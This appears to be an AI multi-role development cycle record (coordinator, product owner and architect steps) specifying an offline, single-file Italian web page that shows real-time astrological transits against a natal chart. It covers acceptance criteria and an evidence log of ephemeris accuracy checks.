---
cycle: 001
status: closed
decision: accepted-by-owner-waiver
opened: 2026-11-15
closed: 2026-11-15
problem: "crea una pagina HTML in cui vengono mostrati i transiti astrologici in tempo reale rispetto ad una carta natale di un utente. Devi usare solo javascript su browser. Inoltre, dovrà evidenziare e descrivere i transiti sia sul diagramma che su una tabella esplicativa"
track: M
---

## Step 1 — Coordinator

[COORDINATOR]: Opening cycle 001.

**Track:** M — Standard (Steps 1 · 2 · 3 · 5 · 7 · 8 · 9 · 10 · 11 · 12). Justification: feature work whose design is still to be decided; it is a single deliverable, not an architectural or cross-cutting change. Steps 4 (Explorer) and 6 (Destroyer) are optional and will be decided at Step 3 based on risk.

**Confidence:** High (problem statement only — no solution implied)

### Problem statement
The user has no way to see, in a single page and in real time, how the current positions of the planets relate to their own natal chart. Specifically missing is a page that:
- takes a user's natal chart (the user's birth data) as the reference,
- shows the *current* astrological transits against it, continuously updated in real time,
- highlights and describes each transit **on the chart diagram**,
- highlights and describes each transit **in an explanatory table**.

### Why now
The operator has just bootstrapped this instance and requested this as the first deliverable. The directory already holds standalone astronomy experiments (`epicycles*.html`), so there is an immediate use for the result and no prior work in this domain to build on.

### Scope
**In scope:**
- A page delivered as HTML, running entirely in the browser
- Use of JavaScript only, as stated by the operator (no server-side component)
- A way to provide/identify the user's natal chart as the reference
- Real-time display of current transits relative to the natal chart
- Highlighting and description of transits on the diagram
- Highlighting and description of transits in an explanatory table
- Correspondence between what the diagram highlights and what the table describes

**Out of scope:**
- Any server, backend, database or account system
- Persistence/sharing beyond what a browser-only page can do by itself
- Forecasting or timelines of future/past transits (the request is real-time only)
- Chart types other than natal-versus-transit (synastry, progressions, solar returns, etc.)
- Native/mobile packaging

**Complexity estimate:** Medium
**Rationale for estimate:** One deliverable, but it combines astronomical calculation, a graphical diagram, a descriptive table, and real-time updating, all under a browser-only constraint.

### Open questions for Step 2 (Product Owner)
These are not resolved here; the Coordinator does not decide them:
- How are the natal data supplied (which inputs), and in which language should the page and descriptions be?
- What level of astronomical accuracy counts as "good enough" for the stated purpose?
- Which transiting bodies, natal points and aspects count as relevant?
- Whether the page may rely on external resources or must be fully self-contained (the operator's "only JavaScript in the browser" needs interpreting).

### Context check
- **Memory lookup:** `.swhouse/memory/` is empty (decisions, patterns, errors, knowledge). No prior entries in this domain.
- **Validation matrix:** this cycle has a user-facing deliverable. `memory/validation/validation_matrix.md` does not exist in this instance, so no validation targets are covered. It must be created, or the VALIDATOR invoked, **before Step 7**. Flagged as a blocker for Step 7.
- **NRC H-item check:** no non-regression checklist exists (`memory/validation/non_regression_checklist.md` absent), so there are no Type-H items and no age-5 trigger. No module trigger can be evaluated: there is no NRC module list to diff against, and this cycle's changed files are not yet known. No H-items triggered this cycle. The module-trigger check must be repeated at Step 9 against the actual changed files.
- **Cognitive diversity note:** single-model deployment (all 12 roles on `agw/claude-sonnet-5-5`). After Steps 3–6, any step that only rephrases its predecessor must be flagged and re-executed before Step 7 (Article 3).

### Next step
Step 2 — PRODUCT OWNER, in a new session.

## Step 2 — Product Owner

[PRODUCT OWNER]: Value definition for cycle 001. I read Step 1, the role definition, the Step 2 protocol, `protocols/ux-coherence.md` and the Constitution articles on evidence and transparency (Art. 5, 6) and on executable validation and visible failure (Art. 16, 17). I define value and acceptance. I do not choose algorithms, libraries or architecture; that is Step 3.

**Confidence:** Medium. The value and the shape of the deliverable are clear from the problem statement. Several conventions (language, orbs, house system, tolerance, supported dates) are not stated by the operator and are recorded below as assumptions, each with its justification.

**Assumptions:**
- **A1 — Language: Italian.** The operator wrote in Italian, so all UI text and transit descriptions are in Italian. This is an assumption, not a stated requirement.
- **A2 — "solo javascript su browser" means no server-side component.** There is no backend, database, account or build step. The page runs in a browser from a single HTML file, in the same style as the existing `epicycles*.html`. I do not read it as "no libraries at all". Evidence: the existing experiments load three.js from a CDN, so the operator has already accepted libraries in this directory. I do add a runtime requirement the operator did not state: **once the file is open, the page makes no network requests** (no CDN, no ephemeris or geocoding API). Reasons: (a) birth data is personal and must not leave the device; (b) a CDN or API outage must not silently break a "real-time" page (Art. 17); (c) the page should work offline. If Step 3 wants a library, it must be embedded in the file, not fetched at runtime. Whether to use one is the Architect's decision.
- **A3 — Single user, single chart.** One person views their own natal chart. Multiple profiles are out of scope.
- **A4 — Natal inputs.** The user supplies local birth date, local birth time and birthplace. Latitude, longitude, UTC offset (including daylight saving for that date) and the resulting UTC instant are derived, never asked for separately (UX Coherence, see below). The Ascendant, Midheaven and houses need birth time and place. The positions of the planets need only the birth instant.
- **A5 — Zodiac and frame: tropical zodiac, geocentric ecliptic longitude of date.** This is the Western default and the framing most users expect. A sidereal zodiac is out of scope.
- **A6 — Transiting bodies (10):** Sun, Moon, Mercury, Venus, Mars, Jupiter, Saturn, Uranus, Neptune, Pluto. **Natal points (up to 12):** the same 10 bodies, plus Ascendant and Midheaven when the birth time is known. A body may transit its own natal position (e.g. transiting Saturn to natal Saturn); these pairs are included.
- **A7 — Aspects: the five major (Ptolemaic) ones:** conjunction 0°, sextile 60°, square 90°, trine 120°, opposition 180°. Minor aspects are out of scope.
- **A8 — Orbs (maximum deviation from the exact angle) by transiting body:**
  - Moon: 1°
  - Sun, Mercury, Venus, Mars: 2°
  - Jupiter, Saturn, Uranus, Neptune, Pluto: 3°

  **This is a convention, not a fact.** I know of no single authoritative orb table, and practice varies between traditions. I chose small values so that the active-transit list stays readable. The operator may change them. The orb table must be shown on the page, so changing it later is a content change.
- **A9 — Accuracy tolerance: 0.1° of ecliptic longitude** against an independent reference ephemeris, for all 10 bodies, the Ascendant and the Midheaven.
  - **Justification.** The tightest orb is 1°, so a 0.1° error is at most 10% of the tightest orb and only moves a transit across an orb boundary within a narrow margin. It also equals about 11 minutes of Moon motion (the Moon moves about 0.55°/h, a figure I am confident of). That is far finer than a user can perceive in a real-time view.
  - **What it does not claim.** The tolerance is a requirement derived from the purpose; it is not a statement of what any method can achieve. If the Architect finds that 0.1° is infeasible or disproportionately costly for some body in the supported date range, the Architect must say so in Step 3 and propose a different tolerance with reasoning. That would return to me, since ACs cannot change after Step 2 without reopening.
  - **Reference-frame differences.** Differences between apparent and geometric positions (nutation, aberration, light-time) are, to my knowledge, of the order of 0.01° or less. Step 9 must confirm this when it compares against the reference.
- **A10 — Supported birth dates: 1900-01-01 to 2100-12-31.** This covers living people and the present. The accuracy criteria are defined only inside this range. Outside it the page refuses visibly; it does not output unverified positions. Gregorian calendar only.
- **A11 — House system: Placidus is the assumed default.** It is the most familiar in the Western tradition, and the name of the system used must be shown on the page. If the Architect finds the cost disproportionate, another named system (for example Whole Sign) is acceptable, provided it is labelled and verified against a reference. **The operator should confirm.**
- **A12 — Browsers:** current versions of Chrome, Firefox and Edge on desktop. Safari and mobile are best-effort.
- **A13 — Interpretation texts are traditional astrology, not science.** Descriptions are symbolic and traditional. The page states this and does not present them as predictions or advice. Producing the text does not require claiming validity.

### Value statement
**Who:** The operator, and any person who knows their birth data and wants to see how today's sky relates to their own natal chart. Context: opening a page on a desktop browser, entering birth data once, and keeping the page open or revisiting it. No astrology expertise is assumed: descriptions in the table are the point.

**Problem:** The operator cannot, today, see in one self-contained page the *current* planetary transits against their own natal chart, continuously up to date, with each transit shown on the wheel and explained in a table. The directory holds only astronomy visual experiments (`epicycles*.html`) and no tool for this.

**Impact of solving it:**
- Observable: after entering birth data once, the user sees every transit currently active against their natal chart on one screen, updated without reloading, on both a wheel and a table. Each transit has a plain-language Italian description, and selecting it on one side highlights it on the other.
- Measurable: zero data re-entry on later visits if the browser stores the data (AC-18); first chart in under 2 minutes of first use (AC-19); positions within 0.1° of an independent ephemeris (AC-22 to AC-26); diagram and table identical in content (AC-54).
- The operator gets a verifiable, offline-capable, private deliverable that no server has to host.

**Impact of NOT solving it:** The operator has no deliverable for the first request of this instance. The only alternative is to use other websites or tools. That means sending birth data to third parties, depending on their availability, and working with no direct link between the wheel and the descriptions in the way requested. The cost is moderate: this is a convenience and personal-use tool, not a critical system. That is why the Must-have list is limited to correctness, consistency and visible failure, and the rest is Should-have.

### UX Coherence Check
**Applies:** Yes

**Trigger:** Q1, Q2, Q3, Q4 and Q5 are all triggered. The feature adds input fields (birth date, time and place). Those fields must agree with one another (the timezone with the place and with the date, because of daylight saving). The user can reach an inconsistent state. The system already holds information the user might be asked for again (the current time, and the birth data on a later visit). Wrong input would produce a silently wrong chart, because every position and aspect depends on it.

**Findings:**
- **F1 (Q1, P2).** New inputs are required. Date, time and place are independent facts and cannot be derived from each other. But the UTC offset, the Ascendant, the Midheaven, the houses and the current date/time are derivable, so there must be no input for them.
- **F2 (Q2, P1).** Coordinates and timezone must be mutually consistent, and the timezone must be consistent with the date through daylight saving. Asking for them as independent fields creates an inconsistent state. Without a server, the timezone cannot be derived from raw coordinates.
- **F3 (Q3, P3).** Reachable inconsistent states: coordinates in one country with the wrong timezone; a local time that does not exist or is ambiguous at a daylight-saving transition; coordinates out of range; a house system that is undefined at polar latitudes.
- **F4 (Q4, P1).** The user must not be asked for the current date/time (it comes from the device clock), and should not have to re-enter birth data on every visit.
- **F5 (Q5, P3).** If the user mistypes the date, picks the wrong timezone, or the device clock is wrong, the output is a plausible-looking but wrong chart with no error. An unknown birth time cannot be silently defaulted (for example to 12:00), because it would make the Ascendant, the houses and the Moon's natal position wrong.

**Resolution:** Each finding becomes an acceptance criterion:
- F1: AC-06 (only date, time and place are asked) and AC-08 (current instant derived).
- F2: AC-09, AC-10 and AC-11 (one-selection path from a city list, plus a manual path that shows the derived timezone offset).
- F3: AC-12, AC-13, AC-14 and AC-15.
- F4: AC-08 and AC-18.
- F5: AC-07, AC-11, AC-14, AC-16, AC-20 and AC-37. Unknown birth time is handled explicitly (AC-17), not defaulted.

### Acceptance criteria

Priorities: **Must-have** (the cycle cannot be accepted without it), **Should-have**, **Nice-to-have**. Per the protocol, content correctness (what the page says and shows) and visual rendering (how it looks) are separated. A deliverable accepted only on appearance has not been accepted on content.

#### A. Delivery and constraints

| ID | Criterion | Priority |
|----|-----------|----------|
| AC-01 | The deliverable is a single HTML file that opens by double-click (`file://`) in current Chrome, Firefox and Edge, with no server component and no build step. | Must-have |
| AC-02 | After the file is open, the browser's network log shows **zero** requests (no CDN, no ephemeris API, no geocoding API), and every feature works with the network disabled. | Must-have |
| AC-03 | The browser console shows no errors or uncaught exceptions on load, during data entry, and during 10 minutes of the page running with a chart displayed. | Must-have |
| AC-04 | All UI text, table texts and diagram labels are in Italian. Names used: signs Ariete, Toro, Gemelli, Cancro, Leone, Vergine, Bilancia, Scorpione, Sagittario, Capricorno, Acquario, Pesci; bodies Sole, Luna, Mercurio, Venere, Marte, Giove, Saturno, Urano, Nettuno, Plutone; aspects congiunzione, sestile, quadrato, trigono, opposizione; points Ascendente, Medio Cielo. This is conditional on assumption A1. | Must-have |
| AC-05 | The page shows a notice that the interpretations are traditional/symbolic, not scientifically validated, and are not predictions or advice (A13). | Must-have |

#### B. Inputs and failure visibility (from the UX Coherence Check)

| ID | Criterion | Priority |
|----|-----------|----------|
| AC-06 | The natal data form asks only for: local birth date, local birth time (hh:mm, or the explicit "ora sconosciuta" option, see AC-17), and birthplace. It has **no** field for UTC offset, Ascendant, sign, house, or the current date/time (F1, F4). | Must-have |
| AC-07 | Every natal field starts empty or with an explicitly labelled default. The chart is not computed or shown until all required fields are valid. Nothing is defaulted silently (F5). | Must-have |
| AC-08 | The current instant used for the transits comes from the device clock and is never asked from the user (F4). | Must-have |
| AC-09 | Birthplace can be chosen from a bundled list of places in **one selection** that supplies latitude, longitude and timezone together (F2). The list contains at least all Italian provincial capitals (capoluoghi di provincia) and all national capitals. The coverage is an assumption: the operator should confirm or adjust it. | Should-have |
| AC-10 | Birthplace can alternatively be given manually as decimal latitude and longitude plus a timezone chosen by IANA name (for example `Europe/Rome`). This path must exist for places not in the list (F2). | Must-have |
| AC-11 | After submitting, the page shows an "interpreted data" block with: local date and time, timezone, the UTC offset applied for that date (including daylight saving), the resulting UTC instant, latitude and longitude. The user can check it at a glance (F5). | Must-have |
| AC-12 | Latitude outside −90..90, longitude outside −180..180, an invalid date, or an empty required field produces a visible message next to the field that names the problem. The chart is not drawn (F3). | Must-have |
| AC-13 | A birth date outside 1900-01-01 to 2100-12-31 is rejected with a visible message that states the supported range (A10). | Must-have |
| AC-14 | A local time that does not exist or is ambiguous because of a daylight-saving change is not resolved silently: the page shows a visible warning that says which interpretation was used (F3, F5). | Must-have |
| AC-15 | If the chosen house system is undefined at the given latitude, the page says so visibly and does not draw invented houses; the planets and their aspects are still shown (F3). | Must-have |
| AC-16 | When the manual path (AC-10) is used and the timezone offset deviates implausibly from the longitude, the page shows a visible plausibility warning. The threshold is chosen and justified by the Architect (F2, F5). | Should-have |
| AC-17 | An explicit "ora sconosciuta" option exists. When chosen: Ascendant, Midheaven and houses are not shown; a notice explains why; natal Moon is excluded from transit calculations, because an unknown time makes its position uncertain by up to about ±6.5° (half a day of Moon motion), which exceeds the 3° maximum orb. | Should-have |
| AC-18 | The natal data is stored only in the browser on the user's device so that a reload does not require re-entry (F4). A visible control erases the stored data. Nothing else is stored, and nothing is sent anywhere. | Should-have |
| AC-19 | A first-time user can enter the birth data and see the first chart in under 2 minutes, measured with a stopwatch on a person who has not used the page before. This is a convention, not a derived figure. | Should-have |

#### C. Content correctness

| ID | Criterion | Priority |
|----|-----------|----------|
| AC-20 | The page computes the **transit instant** from the device clock and displays the date/time used, both local and UTC, so that a wrong device clock is visible (F5). | Must-have |
| AC-21 | The reference frame is the tropical zodiac, geocentric ecliptic longitude of date (A5), and the page names it. | Must-have |
| AC-22 | **Transiting positions.** For each of the 10 bodies and each instant of the verification set (AC-23), the angular difference between the page's longitude and the independent reference longitude, measured on the circle, is ≤ 0.1° (A9). | Must-have |
| AC-23 | **Verification set (Step 9).** At least 5 instants spanning the supported range: 1900-01-01 00:00 UT, 2000-01-01 12:00 TT (J2000.0), 2050-01-01 00:00 UT, 2100-12-31 00:00 UT, and the instant of the test run. The reference longitudes come from an **independent source** (for example JPL Horizons or the Swiss Ephemeris), recorded in the cycle file with source name, query and retrieval date. They must not be produced by the Builder's own implementation (Art. 5, Art. 20). | Must-have |
| AC-24 | **Natal positions.** The 10 natal bodies computed for a birth instant meet the same ≤ 0.1° tolerance for at least 2 test charts whose reference positions come from an independent source (same sourcing rule as AC-23), including one birth with a daylight-saving offset. | Must-have |
| AC-25 | **Ascendant and Midheaven** are within 0.1° of an independent reference for at least 3 locations, including one in the southern hemisphere and one at a latitude above 55°. | Must-have |
| AC-26 | **House cusps** are within 0.1° of an independent reference for the named house system (A11) at the same locations as AC-25, wherever the system is defined. The system's name is shown on the page. | Must-have |
| AC-27 | **Sign and degree display.** A longitude is shown as sign + degrees + arcminutes, with sign boundaries exact: 29.999° shows Ariete 29°59′ and 30.000° shows Toro 0°00′; 359.999° shows Pesci 29°59′ and 0.000° shows Ariete 0°00′. | Must-have |
| AC-28 | **Aspect detection.** For a transiting longitude and a natal longitude, the separation is the shortest arc (0–180°). An aspect is active if and only if |separation − aspect angle| ≤ the orb of the transiting body (A8), inclusive at the limit. Fixture tests include: wrap-around across 0°/360° (359.5° vs 1.0°, conjunction); a value exactly at the orb limit (active); a value just beyond it (not active). | Must-have |
| AC-29 | **Completeness.** All pairs (10 transiting bodies × all natal points, including same-body pairs) are evaluated. On a constructed fixture with known longitudes, the set of transits found equals the expected set: nothing missing and nothing extra. | Must-have |
| AC-30 | **Orb display.** The orb shown for each transit equals |separation − aspect angle| as computed in AC-28, shown with at least 0.1° (or arcminute) precision. The orb table of A8 is visible on the page. | Must-have |
| AC-31 | **Retrograde flag.** The page marks a body as retrograde if and only if its longitude is decreasing at that instant, matching the reference for at least 3 bodies on a date chosen in Step 9. The Sun and the Moon are never marked retrograde. | Should-have |
| AC-32 | **Descriptions: specificity.** Every listed transit has a non-empty Italian description specific to its triple (transiting body, aspect, natal point). The description mentions all three. Two transits that differ in any element of the triple do not have identical descriptions. | Must-have |
| AC-33 | **Descriptions: traceability.** The meanings of the bodies, points and aspects used in the descriptions come from one keyword table whose published source is named in the cycle record (chosen by the Builder; the operator may veto). The nature given to each aspect matches that table (for example, trine and sextile are described as flowing and square and opposition as tense; conjunction depends on the bodies involved). Step 9 checks at least 15 random triples against the table. | Must-have |
| AC-34 | **Applying/separating.** Each transit states whether the aspect is applying (approaching exactness) or separating, matching a reference. This is verified on at least 3 transits at a Step 9 instant. | Should-have |

#### D. Real-time behaviour

| ID | Criterion | Priority |
|----|-----------|----------|
| AC-35 | The positions and the transit list recalculate automatically **at least every 60 seconds**, with no user action and no page reload. A visible "ultimo aggiornamento" timestamp advances. The 60 s figure is justified by the Moon's 0.55°/h: staleness of up to 60 s is about 0.01°, one tenth of the tolerance in A9. | Must-have |
| AC-36 | A transit that enters or leaves its orb appears or disappears in **both** the diagram and the table within one refresh cycle. This is verified using the mechanism in AC-37 at instants just before and after an orb boundary. | Must-have |
| AC-37 | A verification mechanism lets Step 9 compute and display the page for a given instant (needed for AC-22 to AC-26 and AC-36). It is not a primary user control (a past/future timeline is out of scope). While it is in use, the page visibly states that the displayed instant is not the current time (F5). How to build it is the Architect's decision. | Must-have |
| AC-38 | When a hidden browser tab becomes visible again, the page recalculates and shows the current time within 2 seconds (browsers throttle background timers). | Should-have |
| AC-39 | A refresh does not discard the user's selection (AC-47/AC-51) while the selected transit is still active, nor the table scroll position, nor the form contents. If the selected transit leaves its orb, the selection is cleared visibly. | Should-have |
| AC-40 | If the computation or the clock fails, the page shows a visible error banner and labels any stale data as stale. It never keeps displaying old data as if it were current (Art. 17). | Must-have |
| AC-41 | When no transit is active, the diagram and the table show an explicit "nessun transito attivo" message and not an empty area. | Must-have |

#### E. Table (explanatory table of transits)

| ID | Criterion | Priority |
|----|-----------|----------|
| AC-42 | The table has one row per active transit, with at least: transiting body, aspect, natal point, orb, and the description (AC-32). | Must-have |
| AC-43 | The table may also show: sign and degree of the transiting body, the retrograde flag (AC-31), applying/separating (AC-34), and the natal house the transiting body is in (when the time is known). | Should-have |
| AC-44 | The default row order is by ascending orb (tightest first), with a fixed deterministic tie-break, so that the order does not flip between refreshes without a data change. | Should-have |
| AC-45 | A transit with orb ≤ 0.5° is visibly emphasised in the table in the same way as in the diagram (AC-53). The 0.5° threshold is a convention of this specification. | Should-have |
| AC-46 | A compact list of natal positions and current transiting positions (sign, degrees, retrograde) is available, so the user can compare with other sources and check the page (F5). | Should-have |
| AC-47 | Selecting a table row (click or tap) highlights the corresponding aspect line and its two glyphs in the diagram and de-emphasises the others. Selecting it again, or pressing Esc, clears the highlight. | Must-have |

#### F. Diagram content (what the wheel shows, as opposed to how it looks)

| ID | Criterion | Priority |
|----|-----------|----------|
| AC-48 | The wheel shows the 12 signs in zodiacal order, increasing counter-clockwise. With a known birth time, the Ascendant is on the left horizontal axis (9 o'clock) and the house cusps are drawn. With an unknown time, 0° Ariete is at the left. | Must-have |
| AC-49 | Natal points (the 10 bodies, plus Ascendant and Midheaven when the time is known) and the 10 transiting bodies are drawn at their computed longitudes. The angular position of each marker or tick corresponds to the computed longitude within 1° of rendering error (measurable on the rendered output). Natal and transiting points are in visibly distinct rings or styles, and a legend explains them. | Must-have |
| AC-50 | Each active transit is drawn as a line connecting the transiting body to the natal point, styled by aspect type in a way that is distinguishable **without relying on colour alone**. There is no line for a pair that is not active (consistent with AC-28). | Must-have |
| AC-51 | Selecting or hovering a transit line, or one of its two glyphs (click or tap on touch screens; hover is never the only way), highlights that transit, de-emphasises the others, and **shows its description** in a visible panel or tooltip. The description is the same text as in the table row. It also highlights the corresponding table row. | Must-have |
| AC-52 | The diagram has a legend for the glyphs, the aspect line styles and the natal/transit distinction. | Should-have |
| AC-53 | A transit with orb ≤ 0.5° is emphasised in the diagram (for example a thicker line), with the same threshold as AC-45. | Should-have |

#### G. Consistency between diagram and table

| ID | Criterion | Priority |
|----|-----------|----------|
| AC-54 | At any instant, the set of transits (transiting body, aspect, natal point) shown in the diagram is **identical** to the set shown in the table, with the same orb values and the same description texts. This is verified by an automated script at no fewer than 3 distinct instants (including one with no active transit) and across 10 consecutive refreshes. To make this verifiable, each displayed transit must be identifiable by a script in the page, so no OCR or visual comparison is needed. How is for the Architect to decide. | Must-have |
| AC-55 | The diagram and the table are always updated from the same computation: the timestamp and the instant shown are the same for both, and there is no observable state where one has the new data and the other the old. | Must-have |

#### H. Visual rendering

| ID | Criterion | Priority |
|----|-----------|----------|
| AC-56 | At a 1280×720 viewport, the wheel and the table are fully usable without horizontal page scrolling. The wheel fits in the viewport. | Must-have |
| AC-57 | At a 360×640 viewport, the page is usable without horizontal page scrolling; the table may scroll inside its own container. | Should-have |
| AC-58 | Sign and body glyphs render legibly in current Chrome, Firefox and Edge on Windows, with no missing-glyph boxes. They are not replaced by inconsistent coloured emoji. Every body also has a text label in the table. | Must-have |
| AC-59 | On a fixture with a cluster of at least 4 bodies within 8° of longitude, no two glyphs overlap, and each displaced glyph keeps a tick or leader at its true longitude (it must not conflict with AC-49). | Must-have |
| AC-60 | Text has a contrast ratio of at least 4.5:1 against its background (WCAG AA), measured with a tool. | Should-have |
| AC-61 | After a first chart is shown, the first render completes within 2 seconds of submitting the form on a typical laptop. A refresh does not visibly flicker or move elements whose data has not changed. | Should-have |

### Reference values I can offer (not yet verified)
For Step 9, as sanity checks only, **not as ground truth until verified** against the book or an independent ephemeris. These are from memory of Meeus, *Astronomical Algorithms*, 2nd ed.:
- Moon, 1992-04-12 00:00 TD: ecliptic longitude about 133.1627° (Meeus ex. 47.a), a value I recall with fairly high confidence.
- Sun, 1992-10-13 00:00 TD: apparent longitude about 199.909° (Meeus ex. 25.a), which I recall with moderate confidence.

Those instants are in Dynamical Time. The UT/TD difference (about one minute then) moves the Moon by about 0.01°, which is well inside the 0.1° tolerance. **I give no reference longitudes for the planets**; these need to be obtained at Step 9 from an independent source, as stated in AC-23 (Art. 5).

### Out of scope
- Minor aspects (semi-sextile, semi-square, quincunx, sesquiquadrate and others) and aspect or orb configuration by the user.
- Bodies and points beyond A6: lunar nodes, Chiron, asteroids, Lilith, fixed stars, other house systems chosen by the user, sidereal zodiac.
- Transit-to-transit aspects and natal-to-natal aspects as a displayed list. The wheel still shows natal positions.
- Forecasts, timelines, past or future dates as a user feature, the date or time of exactness of a transit, and ingress calendars (AC-37 is for verification only).
- Multiple profiles, accounts, sharing, export, printing, notifications.
- Any server, backend or database, and any network geocoding or ephemeris API.
- Languages other than Italian.
- Birth dates before 1900 or after 2100, and the Julian calendar.
- Full screen-reader accessibility (only the contrast and non-colour-only criteria above).
- Native or mobile packaging.

### Open items for the operator
None of these blocks Step 3, so no escalation is needed. They are assumptions that Step 3 onwards will treat as accepted unless the operator objects before Step 7. Changing one later means reopening this step.
1. **A1 — Italian.** Confirm the language for the UI and the descriptions.
2. **A2 — Libraries.** Confirm that an embedded library is acceptable, and that a page with no network requests after loading is wanted. This is stricter than the existing `epicycles*.html`, which use a CDN.
3. **A8 — Orbs** (Moon 1°, Sun to Mars 2°, Jupiter to Pluto 3°): confirm or give your own table.
4. **A9 — Tolerance of 0.1°:** confirm. The Architect may come back with an infeasibility finding.
5. **A10 — Date range 1900–2100.**
6. **A11 — Placidus** as the house system.
7. **AC-09 — Place list:** whether the Italian provincial capitals and national capitals are the right coverage.
8. **AC-17 — Unknown birth time:** whether this is wanted (Should-have, so the cycle can be accepted without it).

### Next step
Step 3 — ARCHITECT, in a new session. The Architect must run the UX Coherence checklist again, as the protocol requires, and report any acceptance criterion it considers infeasible instead of silently weakening it.

## Step 3 — Architect

[ARCHITECT]: Structural proposal for cycle 001. I read Step 1, Step 2 in full (A1–A13, AC-01…AC-61, UX Coherence Check, open items), `agents/01-architect.md`, the Step 3 section and Track M notes of `protocols/operational-cycle.md`, `protocols/ux-coherence.md`, and Constitution Art. 5, 6, 16, 17, 20. `.swhouse/` holds no `memory/` entries (only `instance.yaml`, `reputation/scores.yaml`, `metrics/summary.yaml`, `cycles/current.md`), so there is no prior decision to reference or contradict. I design; I do not write the deliverable, and I do not start Step 4.

**Confidence:** Medium. High on the ephemeris question (measured against an independent reference, see below). Medium overall because three things are designed but not prototyped or not testable on this machine: glyph-collision layout, SVG rendering at the required viewports, and Firefox behaviour (Firefox is not installed here; only Edge 157.0.4341.60 and Chrome 157.0.8103.51 exist).

**Assumptions:**
- S1. A1–A13 of Step 2 stand as written, except where **Feasibility findings** below lists a conflict or a gap (AC-15, AC-16, AC-17, AC-23, AC-33). Those are reported, not silently changed. ACs cannot change after Step 2 without reopening it; the items needing that are collected in "Decisions for the operator / items returning to Step 2".
- S2. "Single HTML file" (AC-01) allows embedding a MIT-licensed library byte-for-byte inside a `<script>` block (A2 allows this, provided there are no runtime network requests).
- S3. Deliverable code is vanilla JavaScript, no framework, no build step. Reason: AC-01/AC-02, fewer moving parts, and an inline-script CSP (see Single-file architecture).
- S4. Step 9 (Scientist) has network access to query JPL Horizons, and can install the Swiss Ephemeris Node binding as a *test-only* reference. I confirmed both work on this machine today.

### Evidence discipline used in this step
Labels: **[RAN]** I executed it here and have the output. **[READ]** I read it in a source fetched today (2026-11-15). **[RECALLED]** from my background knowledge, not checked now: treat as unverified. **[INFERRED]** my reasoning from the above.

**What I ran (scratch dir `C:\Users\U422756\AppData\Local\Temp\opencode\arch3`, nothing created in `C:\projects\astr`).** After the interruption I re-confirmed the browser/process state, then re-ran the checks whose numbers I needed (localStorage sharing, CSP behaviour, console capture, iframe harness, offset plausibility, polar Asc/MC, ±12 h displacement) so no figure below is quoted from memory:

| Run | What it does | Reference | Independent of the thing measured? |
|---|---|---|---|
| `fetchref.mjs`, `fetchTT.mjs` → `ref.json`, `refTT.json` | Fetches geocentric **apparent ecliptic-of-date longitude** (Horizons quantity 31) for the 10 bodies at **404 instants**: the 4 AC-23 instants (1900-01-01 0h, J2000.0, 2050-01-01 0h, 2100-12-31 0h) + 400 golden-ratio-spaced instants in 1900–2100. Fetched twice: time labelled UT and time labelled TT. | **JPL Horizons API** (`ssd.jpl.nasa.gov/api/horizons.api`), retrieved 2026-11-15. Banner for Jupiter showed `{source: jup365_merged}`, centre GEOCENTRIC. | Yes: separate code and data from every candidate below. |
| `cmp_ae.mjs`, `ae2.mjs`, `ae_now.mjs` | `astronomy-engine` 2.1.19 (npm, MIT) longitudes vs Horizons: UT-labelled, TT-matched, and at the real clock instant. | Horizons | The library's author states it is unit-tested *against* Horizons and NOVAS ([READ], GitHub README), so this is **not a blind test**. See AC-23 note. |
| `proto_std.mjs`, `proto_t2.mjs` | **My own prototype** of the JPL Keplerian-elements method (Standish Table 1 and Table 2a/2b), with my own precession, 4-term nutation, light-time and aberration; Moon and Pluto from Meeus ch.47/ch.37 as implemented in npm `astronomia` (MIT). | Horizons (UT-labelled) | Reference yes. The prototype is my own code, so it is feasibility evidence, **not AC-23 verification**. |
| `proto_vsop.mjs`, `run2/3/6/7.mjs` | **My own prototype** of truncated VSOP87D (data taken from `astronomia`) + Meeus Moon + Meeus Pluto with light-time, aberration, full 1980 nutation series; truncation sweeps, apparent/geometric split, Pluto edge test to 2102. | Horizons (TT-labelled) | Same caveat. |
| `swe_planets.mjs` | Swiss Ephemeris 2.10.03 (npm `sweph`, Moshier built-in) vs Horizons, 404 instants. | Horizons | Two independent references compared with each other. |
| `proto_houses.mjs`, `houses_ae.mjs`, `polar.mjs`, `final_checks.mjs` | **My own** Asc/MC and Placidus iteration vs Swiss Ephemeris `houses()`, 300–400 random (instant, longitude) pairs per latitude over 1900–2100; polar behaviour. | Swiss Ephemeris 2.10.03 (separate C code base) | Reference independent of my code; but both implement the same textbook formulae, so a shared *convention* error would not show (see Houses). |
| `tz.mjs`, `tzbrowser.html`, `tzpy.py`, `plaus.mjs` | Local-time→UTC resolution with `Intl.DateTimeFormat` in Node 26 (ICU 78.3, tzdata 2026e), headless Edge 157 and Chrome 157; cross-check with Python `zoneinfo` (tzdata 2026b); offset-vs-longitude plausibility. | Python zoneinfo | Both consume IANA tzdata, so they agree on *implementation*, not on historical truth. |
| `glyph.html` + screenshots; `ls_csp.html`, `csp2.html`, `siteA/siteB`, `con.html`, `harness.html`, `embed_test.html` | Glyph rendering in headless Edge/Chrome; localStorage persistence and sharing across `file://` pages; CSP blocking of `fetch`; console/uncaught-error capture; iframe harness under `file://`; embedding the 116 KB library in a single page under a restrictive CSP. | n/a (behaviour tests) | n/a |

**Not measured:** a network-log (netlog) capture of "zero requests" (my attempt timed out; Step 9 must do it); Firefox in any form; rendering performance of the SVG wheel; any collision-avoidance algorithm; ΔT beyond the Horizons comparison; the real browsers' tzdata version on the operator's machine.

**Sources (all retrieved 2026-11-15):**
- JPL SSD, *Approximate Positions of the Planets*, https://ssd.jpl.nasa.gov/planets/approx_pos.html [READ]
- JPL Horizons API, https://ssd.jpl.nasa.gov/api/horizons.api (output text defines quantity 31 and the UT/TT/UTC convention) [READ]
- VSOP87 documentation (BDL-9502 text, mirrored at https://github.com/ctdk/vsop87/blob/master/vsop87.txt and https://sourceforge.net/p/gplan/wiki/VSOP87%20Files); CDS catalogue VI/81 https://cdsarc.cds.unistra.fr/viz-bin/ReadMe/VI/81; JEphem page quoting the 1900–2100 precision table from the paper (p. 310): http://www.astrosurf.com/jephem/astro/ephemeris/et300VSOP_en.htm [READ; the 1900–2100 table is a secondary quotation of Bretagnon & Francou 1988, A&A 202, 309]
- `astronomia` models/accuracy page (Meeus simplified ELP: ≈10″ in longitude), https://timcera.bitbucket.io/astronomia/docs/models.html [READ]
- Astronomy Engine README and licence, https://github.com/cosinekitty/astronomy ; npm `astronomy-engine@2.1.19` (`npm view`: licence MIT, unpacked 1,838,627 B) [READ]
